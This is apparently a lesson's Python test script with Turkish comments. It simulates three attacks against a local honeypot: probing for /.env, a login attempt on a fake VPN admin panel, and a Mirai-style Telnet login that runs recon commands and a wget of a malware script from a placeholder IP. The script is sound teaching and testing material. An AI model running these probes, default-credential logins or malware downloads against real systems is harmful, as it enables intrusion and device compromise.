"""Ders 3 Test Scripti: Medium-Interaction Saldiri Simulasyonu.

3 gercekci saldiri senaryosunu calistirir:
  1) Web Tarayici Botu -> /.env gizli yapilandirma dosyasini arar (Nikto/Gobuster gibi)
  2) Web Brute-Force    -> Sahte VPN Admin panelinde sifre dener (POST /login)
  3) Telnet/Mirai Botu  -> Router'a giris yapar, kesif komutlari calistirir ve
                           sahte malware indirmeye calisir (wget http://...)
"""

from __future__ import annotations

import asyncio

HOST = "127.0.0.1"


async def attack_web_env_probe() -> None:
    """Senaryo 1: Web sunucusunda unutulmus /.env dosyasi avlayan tarayici."""
    reader, writer = await asyncio.open_connection(HOST, 8080)
    req = (
        "GET /.env HTTP/1.1\r\n"
        "Host: 127.0.0.1:8080\r\n"
        "User-Agent: Nikto/2.5.0\r\n"
        "\r\n"
    )
    writer.write(req.encode())
    await writer.drain()
    resp = (await reader.read(1024)).decode(errors="replace")
    status_line = resp.splitlines()[0] if resp else ""
    print(f"[Web Tarayici] GET /.env -> Yanit: {status_line}")
    writer.close()
    await writer.wait_closed()


async def attack_web_login_bruteforce() -> None:
    """Senaryo 2: Sahte Admin paneline POST /login ile sifre denemesi."""
    reader, writer = await asyncio.open_connection(HOST, 8080)
    body = "username=admin&password=Kovan2026!"
    req = (
        "POST /login HTTP/1.1\r\n"
        "Host: 127.0.0.1:8080\r\n"
        "User-Agent: Hydra/9.5\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        "\r\n"
        f"{body}"
    )
    writer.write(req.encode())
    await writer.drain()
    resp = (await reader.read(1024)).decode(errors="replace")
    status_line = resp.splitlines()[0] if resp else ""
    print(f"[Web Brute]    POST /login (admin / Kovan2026!) -> Yanit: {status_line}")
    writer.close()
    await writer.wait_closed()


async def attack_telnet_post_exploitation() -> None:
    """Senaryo 3: Telnet router'a girip komut calistiran Mirai benzeri bot."""
    reader, writer = await asyncio.open_connection(HOST, 2323)

    # Banner + login prompt oku
    await reader.read(1024)
    writer.write(b"root\r\n")
    await writer.drain()

    # Password prompt oku
    await reader.read(1024)
    writer.write(b"toor123\r\n")
    await writer.drain()

    # Hos geldin mesaji + ilk shell prompt'u oku
    await reader.read(1024)

    cmds = [
        "whoami",
        "ls",
        "wget http://198.51.100.77/mirai_arm7.sh",
        "exit",
    ]
    for cmd in cmds:
        writer.write((cmd + "\r\n").encode())
        await writer.drain()
        reply = (await reader.read(1024)).decode(errors="replace").strip()
        first_line = reply.splitlines()[0] if reply else ""
        print(f"[Telnet Bot]   $ {cmd:<40} -> {first_line}")
        await asyncio.sleep(0.05)

    writer.close()
    await writer.wait_closed()


async def run_medium_attacks() -> None:
    await attack_web_env_probe()
    await asyncio.sleep(0.1)
    await attack_web_login_bruteforce()
    await asyncio.sleep(0.1)
    await attack_telnet_post_exploitation()


if __name__ == "__main__":
    asyncio.run(run_medium_attacks())
